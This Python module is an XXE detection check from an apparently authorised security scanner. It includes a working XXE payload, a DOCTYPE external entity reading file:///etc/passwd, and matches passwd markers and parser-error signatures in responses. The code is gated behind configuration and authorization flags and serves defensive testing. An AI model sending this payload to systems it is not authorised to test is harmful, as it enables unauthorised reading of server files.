"""XML External Entity (XXE) injection detection.

Detection principle: POST a minimal XML document containing a DOCTYPE with an
external entity that reads a well-known local file (file:///etc/passwd).
Confirmation requires the known file marker ("root:x:" / "root:*:") to appear
in the response while absent from baseline.

A secondary signal — an XML parser error that explicitly references external
entity handling (e.g. "failed to load external entity") — confirms the parser
PROCESSES external entities even when content isn't returned.

SAFETY & OPERATIONAL GUARANTEES:
- Disabled by default; requires checks.xxe.enabled + authorization.acknowledged.
- READ-ONLY: the only entity URI used is file:///etc/passwd (world-readable
  proof file). No outbound HTTP/ftp entity URIs, no parameter entities, no
  billion-laughs expansion payloads.
- At most 2 XML POST probes per target.
- Evidence stores only the technique and marker name — file contents and
  response bodies are NEVER stored.
"""

import urllib.parse
import uuid

from challenger.checks.base import Check, CheckContext, CheckResult, make_error_finding
from challenger.checks.injection_common import (
    endpoint_probe_allowed,
    get_baseline_response,
    injection_gates,
)
from challenger.models import Confidence, Finding, FindingStatus, Observation, Severity
from challenger.net.transport import NetworkResponse, Target
from challenger.verification.refute import apply_outcome, refute_gate

_FILE_READ_XML = (
    b'<?xml version="1.0" encoding="UTF-8"?>'
    b'<!DOCTYPE challenger [<!ENTITY challenger SYSTEM "file:///etc/passwd">]>'
    b"<challenger>&challenger;</challenger>"
)

_NEUTRAL_XML = (
    b'<?xml version="1.0" encoding="UTF-8"?>'
    b"<challenger>challenger-neutral</challenger>"
)

_ENTITY_ERROR_SIGNATURES: tuple[str, ...] = (
    "failed to load external entity",
    "external entity",
    "java.io.filenotfoundexception: /etc/passwd",
)

_PASSWD_MARKERS: tuple[str, ...] = ("root:x:", "root:*:")

_XML_HEADERS = [("Content-Type", "application/xml")]


class XXECheck(Check):
    """XXE confirmation check.

    Kill-chain phase: exploitation_confirmation — returned file content is
    proof the XML parser resolved an attacker-defined external entity.
    """

    name: str = "xxe"
    required: bool = False

    def _probe_single_xml_target(
        self,
        ctx: CheckContext,
        target_obj: Target,
        method: str,
        baseline: NetworkResponse,
        *,
        is_root: bool,
        explicit_url: str | None = None,
        observations: list[Observation],
        findings: list[Finding],
    ) -> bool:
        baseline_text = baseline.body.decode("utf-8", errors="replace")
        baseline_lower = baseline_text.lower()

        if is_root:
            obs_id = f"{ctx.run_id}-obs-xxe-{uuid.uuid4().hex[:6]}"
            finding_id = f"{ctx.run_id}-find-xxe"
            stable_key = "xxe"
        else:
            path_slug = (target_obj.path or "/").strip("/").replace("/", "_") or "root"
            obs_id = f"{ctx.run_id}-obs-xxe-{path_slug}-{uuid.uuid4().hex[:6]}"
            finding_id = f"{ctx.run_id}-find-xxe-{path_slug}"
            stable_key = f"xxe_{path_slug}"

        extra_kwargs: dict = {}
        if explicit_url:
            extra_kwargs["target_url"] = explicit_url

        try:
            probe = ctx.transport.request(
                method, target_obj, headers=_XML_HEADERS, body=_FILE_READ_XML
            )
        except Exception as exc:
            err_obs = Observation(
                id=obs_id,
                run_id=ctx.run_id,
                check=self.name,
                kind="xxe_probe_error",
                evidence={"endpoint": f"{target_obj.origin}{target_obj.path}", "error": str(exc)},
                timestamp=ctx.current_iso_timestamp,
            )
            observations.append(err_obs)
            findings.append(
                make_error_finding(
                    ctx,
                    check_name=self.name,
                    reason_code="probe_request_failed",
                    message=f"XXE probe failed: {exc}",
                    observation_ids=[obs_id],
                )
            )
            return False

        probe_text = probe.body.decode("utf-8", errors="replace")
        probe_lower = probe_text.lower()

        soft404 = ctx.get_soft404_baseline()
        is_soft404 = (
            soft404 is not None
            and soft404.matches_response(probe.status_code, probe.body, probed_path=target_obj.path)
        )

        marker_hit = (
            next(
                (m for m in _PASSWD_MARKERS if m in probe_lower and m not in baseline_lower),
                None,
            )
            if not is_soft404
            else None
        )
        entity_error = (
            next(
                (s for s in _ENTITY_ERROR_SIGNATURES if s in probe_lower and s not in baseline_lower),
                None,
            )
            if marker_hit is None and not is_soft404
            else None
        )

        neutral_reproduced = False
        refute_outcome = None
        if marker_hit is not None or entity_error is not None:
            target_sig = marker_hit if marker_hit is not None else entity_error
            try:
                neutral_resp = ctx.transport.request(
                    method, target_obj, headers=_XML_HEADERS, body=_NEUTRAL_XML
                )
                neutral_lower = neutral_resp.body.decode("utf-8", errors="replace").lower()
                if target_sig and target_sig in neutral_lower:
                    neutral_reproduced = True
            except Exception:
                pass
            if not neutral_reproduced and is_root:
                refute_outcome = refute_gate(
                    ctx,
                    param=None,
                    signal_fn=lambda r, sig=target_sig: (
                        sig is not None and sig in r.body.decode("utf-8", errors="replace").lower()
                    ),
                )

        evidence = {
            "endpoint": explicit_url or f"{ctx.target.origin}{ctx.target.path}",
            "file_marker_detected": marker_hit is not None,
            "entity_error_signature": entity_error,
            "probe_status": probe.status_code,
            "soft404_shell": is_soft404,
            "neutral_xml_reproduced": neutral_reproduced,
        }
        if refute_outcome is not None:
            evidence["refute_votes"] = refute_outcome.to_evidence()

        obs = Observation(
            id=obs_id,
            run_id=ctx.run_id,
            check=self.name,
            kind="xxe_probe_result",
            evidence=evidence,
            timestamp=ctx.current_iso_timestamp,
        )
        observations.append(obs)

        if neutral_reproduced:
            findings.append(
                Finding(
                    id=finding_id,
                    run_id=ctx.run_id,
                    check=self.name,
                    status=FindingStatus.rejected,
                    severity=None,
                    confidence=Confidence.high,
                    rationale=(
                        "Signal reproduced when sending a neutral XML document without DOCTYPE or "
                        "external entities — XXE probe signal refuted."
                    ),
                    verification_predicate="external_entity_resolution_evidence == False",
                    observation_ids=[obs_id],
                    reason_code="xxe_neutral_xml_reproduced",
                    timestamp=ctx.current_iso_timestamp,
                    rule_id="xxe_external_entity",
                    target_origin=ctx.target.origin,
                    stable_key=stable_key,
                    **extra_kwargs,
                )
            )
        elif marker_hit is not None:
            status, severity, reason_code, rationale = apply_outcome(
                FindingStatus.confirmed,
                Severity.high,
                "xxe_file_content_returned",
                (
                    "XML document with an external entity pointing to file:///etc/passwd returned "
                    "the known passwd-file marker in the response, absent from baseline and neutral XML. "
                    "The XML parser resolved the attacker-defined entity — XXE confirmed. Read-only proof; "
                    "file contents were not stored. (CWE-611)"
                ),
                refute_outcome,
            )
            findings.append(
                Finding(
                    id=finding_id,
                    run_id=ctx.run_id,
                    check=self.name,
                    status=status,
                    severity=severity,
                    confidence=Confidence.high if status == FindingStatus.confirmed else Confidence.medium,
                    rationale=rationale,
                    verification_predicate="external_entity_file_content_returned == True",
                    observation_ids=[obs_id],
                    reason_code=reason_code,
                    timestamp=ctx.current_iso_timestamp,
                    rule_id="xxe_external_entity",
                    target_origin=ctx.target.origin,
                    stable_key=stable_key,
                    **extra_kwargs,
                )
            )
        elif entity_error is not None:
            status, severity, reason_code, rationale = apply_outcome(
                FindingStatus.candidate,
                None,
                "xxe_entity_parser_error",
                (
                    f"XML parser error referencing external entity handling ('{entity_error}') "
                    "appeared after the DOCTYPE probe and was absent from baseline and neutral XML. "
                    "Parser error alone is treated as a candidate signal pending external-entity "
                    "content or callback confirmation. (CWE-611)"
                ),
                refute_outcome,
            )
            findings.append(
                Finding(
                    id=finding_id,
                    run_id=ctx.run_id,
                    check=self.name,
                    status=status,
                    severity=severity,
                    confidence=Confidence.medium,
                    rationale=rationale,
                    verification_predicate="external_entity_parser_error_detected == True",
                    observation_ids=[obs_id],
                    reason_code=reason_code,
                    timestamp=ctx.current_iso_timestamp,
                    rule_id="xxe_external_entity",
                    target_origin=ctx.target.origin,
                    stable_key=stable_key,
                    **extra_kwargs,
                )
            )
        else:
            findings.append(
                Finding(
                    id=finding_id,
                    run_id=ctx.run_id,
                    check=self.name,
                    status=FindingStatus.rejected,
                    severity=None,
                    confidence=Confidence.high,
                    rationale=(
                        "No external entity resolution evidence (no file markers, no entity parser "
                        "errors); this does not show the endpoint is safe — it may not accept XML."
                    ),
                    verification_predicate="external_entity_resolution_evidence == False",
                    observation_ids=[obs_id],
                    reason_code="no_xxe_evidence",
                    timestamp=ctx.current_iso_timestamp,
                    rule_id="xxe_external_entity",
                    target_origin=ctx.target.origin,
                    stable_key=stable_key,
                    **extra_kwargs,
                )
            )
        return True

    def run(self, ctx: CheckContext) -> CheckResult:
        cfg = getattr(ctx.config.checks, "xxe", None)
        gated = injection_gates(ctx, self.name, cfg)
        if gated is not None:
            return gated

        baseline, err = get_baseline_response(ctx, self.name)
        if err is not None:
            return err

        observations: list[Observation] = []
        findings: list[Finding] = []

        root_ok = self._probe_single_xml_target(
            ctx,
            ctx.target,
            "POST",
            baseline,
            is_root=True,
            observations=observations,
            findings=findings,
        )
        if not root_ok and not getattr(ctx, "endpoints", None):
            return CheckResult(observations=observations, findings=findings)

        if getattr(ctx.config.checks, "allow_state_changing_probes", False):
            seen_paths: set[str] = {ctx.target.path or "/"}
            for ep in getattr(ctx, "endpoints", ()) or ():
                if "xml" not in (getattr(ep, "content_type", "") or "").lower():
                    continue
                if not endpoint_probe_allowed(ep, ctx.config):
                    continue
                parsed = urllib.parse.urlsplit(ep.url)
                ep_path = parsed.path or "/"
                if ep_path in seen_paths:
                    continue
                seen_paths.add(ep_path)
                ep_target = Target(
                    scheme=parsed.scheme or ctx.target.scheme,
                    hostname=parsed.hostname or ctx.target.hostname,
                    port=parsed.port or ctx.target.port,
                    path=ep_path,
                    query=parsed.query,
                )
                ep_method = (getattr(ep, "method", None) or "POST").upper()
                try:
                    ep_base = ctx.transport.request(
                        ep_method, ep_target, headers=_XML_HEADERS, body=_NEUTRAL_XML
                    )
                except Exception:
                    ep_base = baseline
                self._probe_single_xml_target(
                    ctx,
                    ep_target,
                    ep_method,
                    ep_base,
                    is_root=False,
                    explicit_url=ep.url,
                    observations=observations,
                    findings=findings,
                )

        return CheckResult(observations=observations, findings=findings)
